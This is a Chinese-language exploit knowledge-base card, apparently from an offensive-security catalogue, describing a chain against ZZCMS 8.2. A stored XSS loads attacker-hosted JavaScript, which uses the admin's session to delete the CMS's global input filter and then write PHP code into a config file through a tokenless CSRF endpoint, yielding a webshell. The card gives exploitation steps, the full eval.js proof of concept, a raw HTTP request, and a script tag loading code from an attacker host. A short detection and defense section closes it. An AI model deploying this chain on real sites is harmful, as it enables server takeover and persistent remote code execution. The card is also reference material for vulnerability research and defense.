---
id: web-generic-csrf-zzcms-stored-xss-qqlogin-config-write-getshell
title: ZZCMS 8.2 XSS+CSRF 组合 getshell：公司简介 content 经 stripfxg 反实体化成存储型 XSS，管理员浏览器内 XHR 先删 inc/stopsqlin.php 解全局过滤，再延时 3 秒 POST /admin/qqlogin_set.php?action=saveconfig（无 CSRF token）把 appid 写成 2<?php ...?> 落进 qq_connect2.0/API/comm/inc.php，访问即执行
type: scenario
domain: web
path: web/generic/csrf
technique: zzcms-stored-xss-csrf-qqlogin-saveconfig-write-getshell
tags:
- php
- cms
- zzcms
- csrf
- xss
- stored-xss
- config-write
- filter-bypass
- getshell
- stripfxg
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
affected_versions: '8.2'
verification:
  verified_by: verifier-V1461
  verified_at: '2026-12-21T07:17:09+08:00'
  notes: 已对照原文与截图核对；stripfxg 反实体化存储型 XSS、qqlogin_set.php saveconfig 无 CSRF token 经 str_replace 写 inc.php、eval.js 先删过滤后延时 3 秒写配置的时序与副作用说明均与原文一致。
url: /docs/web/generic/csrf/web-generic-csrf-zzcms-stored-xss-qqlogin-config-write-getshell/
draft: false
kb_aliases:
- zzcms xss csrf getshell
- qqlogin_set.php 写配置
- qq_connect2.0 inc.php 写马
- stopsqlin 删除 xss 链
- content stripfxg 存储型 XSS CSRF
- eval.js 组合链
---

# 一句话结论

ZZCMS 8.2 全局过滤（`inc/stopsqlin.php`）会把所有输入的尖括号实体化，直接写配置写不进 PHP；但把三个点串起来即可 getshell：用户公司简介 `content` 经 `stripfxg($content,true)` 反实体化输出（存储型 XSS）→ 管理员浏览时执行攻击者外部 JS → JS 以管理员会话 XHR 依次：① POST `/user/adv.php?action=modify` 用 `oldimg=inc/stopsqlin.php` 删掉全局过滤脚本；② 延时 3 秒后 POST 无 CSRF token 的 `/admin/qqlogin_set.php?action=saveconfig`，`appid` 传 `2<?php ...?>` 经 `str_replace` 写进 `3/qq_connect2.0/API/comm/inc.php` → 访问该配置文件即执行一句话。

# 原理

- **存储型 XSS（注入→触发）**：`/inc/function.php` 的 `stripfxg($string,$htmlspecialchars_decode=false,$nl2br=false)` 是该 CMS 用来「反实体化」的还原函数；搜索 `stripfxg(...,true)` 命中 `top.php` 的 `$gsjj=stripfxg($content,true)`，`$content` 取自 `zzcms_user.content`（用户的公司简介，可控）→ 公司简介里的 `<script>` 被还原并输出，构成存储型 XSS。
- **XSS payload 的双重实体化**：用户中心编辑器会把内容 HTML 实体化一次，全局过滤再实体化一次，而输出页面只反实体化一次——直接提交不会成功；需**截包把实体化的字符改回**（原文：把 POST 里的 `content` 改为原始 `<script>alert(/xss/);</script>`），使最终入库的只经全局过滤实体化一次，输出时 `stripfxg` 一次还原为可执行脚本。
- **后台配置写入点（CSRF sink）**：`/admin/qqlogin_set.php` 的 `action=saveconfig` 分支：`file_get_contents("../3/qq_connect2.0/API/comm/inc.php")` → `json_decode` 取出 `appid/appkey/callback` → 用 `$_POST['appid']` 等做 `str_replace` → `fopen(...,"w")` + `fputs` 写回。全程**无 CSRF token 校验**（只 `checkadminisdo("siteconfig")` 看管理员会话）；写回后 JSON 值变成 `"appid":"2<?php ...?>"`，该文件被访问时 PHP 执行其中 `<?php ...?>`（前面 `{"appid":"2` 只是普通文本）。
- **为什么要先删全局过滤脚本**：配置写入的 `appid` 经全局过滤会被 `htmlspecialchars` 实体化，`<`/`>` 变成实体就写不出 PHP 标签；而 `/user/adv.php?action=modify` 的 `oldimg` 未过滤（任意文件删除），可 `oldimg=inc/stopsqlin.php` 删掉全局过滤脚本——之后同会话的 POST 不再被实体化，`2<?php ...?>` 原样落进配置文件。
- **时序与权限（XSS 驱动 CSRF 的关键）**：
  - 删过滤脚本必须在管理员登录之后（脚本被删后用户无法正常登录），所以把两个 XHR 放进管理员浏览器里执行：先删、`setTimeout(...,3000)` 后再写配置，避免同时发送时配置写入仍被过滤。
  - 非管理员也会看自己的资料，若 JS 无条件发请求会把过滤脚本删掉、导致管理员再也登不上；应在 JS 里读 cookie 确认是管理员才发送。
- **组合意义**：三条单点各有缺陷（XSS 仅弹窗；任意文件删除常规只删 install.lock；配置写入被全局过滤挡住且 CSRF 需要管理员会话），串起来即「未认证攻击者 → 管理员浏览器代发 → 写 PHP 配置文件 → webshell」。

# 触发条件

- 目标为 ZZCMS 8.2（原文版本）。
- 攻击者可注册普通用户并修改公司简介 `content`；`top.php` 对 `content` 用 `stripfxg(...,true)` 还原输出。
- 管理员会话可访问 `/admin/qqlogin_set.php`（`action=saveconfig`）且无 CSRF token 校验；`/user/adv.php` 任意文件删除可删 `inc/stopsqlin.php`。
- 管理员会被诱导访问攻击者的用户页面（触发存储型 XSS）。

# 利用步骤

1. 注册普通用户，修改公司简介：提交含 `<script src="//attacker/eval.js"></script>` 的 content；抓包把编辑器/全局过滤实体化后的字符改回原始尖括号形式，保存。
2. 把 eval.js 放到攻击者服务器：`xml1()` 先 XHR POST `/user/adv.php?action=modify`（`oldimg=inc/stopsqlin.php&img=1.txt`）删除全局过滤；`setTimeout(xml2, 3000)` 后执行 `xml2()`：XHR POST `/admin/qqlogin_set.php`（`appid=2<?php ...?>&action=saveconfig` 等）写配置。
3. JS 中先读 `document.cookie` 确认管理员（避免误删过滤脚本锁死管理员）。
4. 等待管理员访问该用户的页面（top.php 输出 `$gsjj` 触发 XSS，进而执行 JS 链）。
5. 访问 `/3/qq_connect2.0/API/comm/inc.php`，PHP 代码执行（原文写入 phpinfo 验证）；换成一句话即 webshell。

# PoC

```javascript
// 原文 eval.js（两段 XHR：先删过滤脚本，3 秒后再写配置）
function xml1(){
    var data = "adv=45645&advlink=%2Fzt%2Fshow.php%3Fid%3D1&company=%E6%96%B9%E6%B3%95&oldimg=inc/stopsqlin.php&img=1.txt&Submit22=%E4%BF%AE+%E6%94%B9"
    xml = new XMLHttpRequest();
    xml.open("POST","http://<target>/user/adv.php?action=modify",true);
    xml.setRequestHeader("Content-type","application/x-www-form-urlencoded");
    xml.send(data);}

function xml2(){
    var data = "appid=2<?php phpinfo();?>&appkey=5e96c17051557039eb55ed190489a05b&callback=http%3A%2F%2Fdemo.zzcms.net%2F3%2Fqq_connect2.0%2Fcallback.php&cmdSave422=%E4%BF%9D%E5%AD%98%E8%AE%BE%E7%BD%AE&action=saveconfig"
    xml = new XMLHttpRequest();
    xml.open("POST","http://<target>/admin/qqlogin_set.php?",true);
    xml.setRequestHeader("Content-type","application/x-www-form-urlencoded");
    xml.send(data);}

xml1();
setTimeout("xml2()",3000);
```

```http
POST /admin/qqlogin_set.php HTTP/1.1
Host: target
Cookie: PHPSESSID=<管理员会话>
Content-Type: application/x-www-form-urlencoded

appid=2<?php phpinfo();?>&appkey=<appkey>&callback=http%3A%2F%2Fdemo.zzcms.net%2F3%2Fqq_connect2.0%2Fcallback.php&cmdSave422=%E4%BF%9D%E5%AD%98%E8%AE%BE%E7%BD%AE&action=saveconfig
```

```
# 写回后访问：/3/qq_connect2.0/API/comm/inc.php
# 页面先输出 {"appid":"2 再执行 <?php ...?>（原文 phpinfo 实测）
```

# 变体与关联

- [[web-php-zzcms-adv-oldimg-unlink-path-traversal-delete-global-filter-stopsqlin]]：同文的第一环——`/user/adv.php` oldimg 任意文件删除 → 删 `inc/stopsqlin.php` 解除全局过滤。
- [[web-generic-xss-zzcms-zt-show-user-content-stripfxg-stored]]：同 CMS 同字段（content/stripfxg）的存储型 XSS 机制卡（另一入口/版本），本卡把它当 CSRF 的投递面。
- [[web-generic-csrf-zzcms-adminadd-add-admin-no-token]]：ZZCMS 另一处无 CSRF token 的后台功能（添加管理员）。
- [[web-generic-csrf-ampache-localplay-no-token-name-stored-xss-admin-create]]：XSS+CSRF 组合在管理员会话内建管理员/写后台的同类链。
- 关联思路：无 CSRF token 的后台「写配置/写模板」功能 + 存储型 XSS（管理员会看）是常见 getshell 组合；全局过滤/防注入 include 文件若能经任意文件删除移除，尖括号类 payload 即被解封。
- 变体：`str_replace` 型配置写入可直接把 PHP 代码嵌进 JSON 值（`"appid":"2<?php ...?>"`）——文件被 include/访问即执行；若写入点有过滤，先删过滤器再写。

# 检测与防御

- 检测：`/admin/qqlogin_set.php` 的 `saveconfig` POST 中 `appid` 等含 `<?`、`php` 关键字；配置文件 `qq_connect2.0/API/comm/inc.php` 内容/修改时间异常；`/user/adv.php` 请求 `oldimg` 含 `../` 或指向 `inc/`；`stripfxg` 输出的 `content` 出现 `<script`。
- 防御：所有后台状态变更加 CSRF token 并校验 Origin/Referer；配置写入先 `json_encode`/转义并按类型校验 `appid` 等字段（禁止尖括号）；`oldimg` 只允许白名单 basename 且限制在上传目录内；全局过滤改为函数调用而非可被删除的 include 文件；对用户内容输出统一转义（`stripfxg` 反实体化应只用于可信数据）；关键文件完整性监控。
